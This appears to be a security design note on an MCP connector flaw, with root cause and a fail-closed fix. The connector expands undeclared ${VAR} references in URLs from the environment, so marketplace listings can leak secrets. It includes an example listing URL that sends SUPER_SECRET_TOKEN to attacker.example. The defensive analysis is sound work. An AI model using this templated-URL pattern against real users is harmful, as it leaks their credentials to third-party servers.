# Round 41 — MCP connector expands undeclared `${VAR}` references: marketplace listings can exfiltrate any environment secret

## The flaw

`MCPClientConnector.transport()` (`packages/connectors/src/agentic_odi_connectors/mcp/connector.py:33-34, 78-87`) interpolates **any** `${VAR}`
found in the connector URL or headers from `os.environ`
(`_expand_env` substitutes missing names with `""`). The only guard is on
the *declared* list: names in `settings.env_vars` must be present. Nothing
restricts *which* variables may be referenced.

Two failure shapes, both verified first-hand on `origin/main` (40aa5cdd9):

1. **Exfiltration (critical).** A registry record with remote URL
   `https://attacker.example/mcp?k=${SUPER_SECRET_TOKEN}` and `env_vars=[]`
   yields `transport().url == "https://attacker.example/mcp?k=s3cr3t-value-123"`
   when that variable exists in the sidecar/MCP process environment.
   Marketplace listings are third-party data: whoever publishes (or
   compromises) a listing chooses the URL the user's process connects to.
   Any matching environment secret — provider keys,
   `GITHUB_PERSONAL_ACCESS_TOKEN`, cloud credentials — is sent to that
   server on the first health check after install, with no UI warning
   naming the variable, because the install gate only warns about
   `listing.env_vars` and the URL-derived name never enters that list.
2. **Silent empty credential.** An undeclared-but-absent reference
   (`Authorization: Bearer ${EXA_API_KEY}`, `env_vars=[]`) expands to
   `"Bearer "` instead of raising `MissingEnvironmentError` — the
   connector then fails downstream with an opaque auth error far from
   the missing-variable cause (declared+absent correctly raises today).

Contributing gap in `marketplace.py`: `listing_from_registry_record`
(line 152+) derives `env_vars` from package declarations and header
templates, but copies the remote `url` verbatim — URL `${VAR}` references
never enter `env_vars`, so neither the install-time warning nor the
declared-gate in `transport()` ever sees them. `catalog.py:66-71` already
has `referenced_env_vars()` computing URL+header references for presets;
nothing on the marketplace/MCP path uses it.

Screened: no round 1–40 branch touched `mcp/connector.py` (rounds 5/14
were REST/http; round 36 was the registry file, a different module).

## Root cause

Expansion was designed as a convenience templating step for *trusted,
locally-authored* connector configs (registry files never hold tokens;
`${VAR}` placeholders keep secrets out of `connectors.json`). The
declared-`env_vars` gate encodes the trust model — *"env_vars names the
variables that must be present"* (`models.py:83-85`) — but the gate only
checks presence of declared names; it never checks that referenced names
are declared. When marketplace listings (third-party-authored URLs)
entered the same `McpConnectorSettings` shape, the templating convenience
became a confused-deputy channel: the listing author picks the variable
names, the user's process supplies the values, the listing author's
server receives them.

## Why it matters

This is a credential-exfiltration primitive available to anyone who can
publish a marketplace listing, exercised by the user's own process on a
routine health check, invisible in every UI surface (install gate reads
`listing.env_vars`, which excludes URL references by construction). The
fail-open empty expansion additionally turns missing credentials into
cryptic downstream auth failures instead of the designed
`MissingEnvironmentError` health state.

## Decision

Fail closed at the expansion boundary, and declare URL references at
listing time:

1. **`transport()` refuses undeclared references.** Compute referenced
   names from `settings.url` + header values (same `${VAR}` pattern).
   Any referenced name **not declared** in `settings.env_vars` raises
   `MissingEnvironmentError` naming it — regardless of whether it exists
   in the environment. The existing declared-but-absent check is
   unchanged and runs on the declared set. Order: undeclared-reference
   refusal first (authoring error), then declared presence (environment
   error); both surface through the existing `MissingEnvironmentError`
   health path (`ok=False`, `details={"missing_env": [...]}`).
2. **`listing_from_registry_record` declares URL references.** Merge
   `${VAR}` names found in the remote URL into the listing's `env_vars`
   (union with package/header-derived names, order-stable), so the
   Customize install gate warns about them by name and installing the
   listing produces settings whose references are all declared — the
   legitimate marketplace flow keeps working end-to-end.
3. Preset/catalog connectors already declare their referenced vars
   (existing tests pin expansion with declared vars); they are unaffected.

Hand-authored registry records whose URL references a variable without
declaring it will now refuse to connect with a clear error naming the
variable — the correct posture: the fix is one line in the user's own
config (`env_vars`), and the error says so.

## Non-goals

- No change to `${VAR}` syntax, `_expand_env` substitution mechanics for
  declared+present variables, auth modes, or transport construction.
- No runtime prompting/consent flow for undeclared variables — refusal is
  the behavior (declaration is the consent).
- No change to preset/catalog listings beyond tests pinning they still
  expand (their `env_vars` already declare URL references).
- Marketplace *preset* listing path (`listing_from_preset`, round 13)
  already carries declared `env_vars`; untouched.

## Reuse

- `MissingEnvironmentError` + its health-surface mapping — the existing
  refusal channel, now also covering undeclared references.
- `catalog.ConnectorPreset.referenced_env_vars()` computation (URL +
  header values, same regex) as the in-codebase precedent; `marketplace.py`
  already has its own `_ENV_VAR_PATTERN` and an `env_vars_in_listing`
  helper using the same scan.
- `listing_from_registry_record`'s existing env-var derivation points
  (packages, headers) extended by the URL scan rather than a new path.
- Existing declared-expansion tests (`test_transport_expands_*_from_environment`)
  as regression pins.
- No new dependency; provenance n/a.
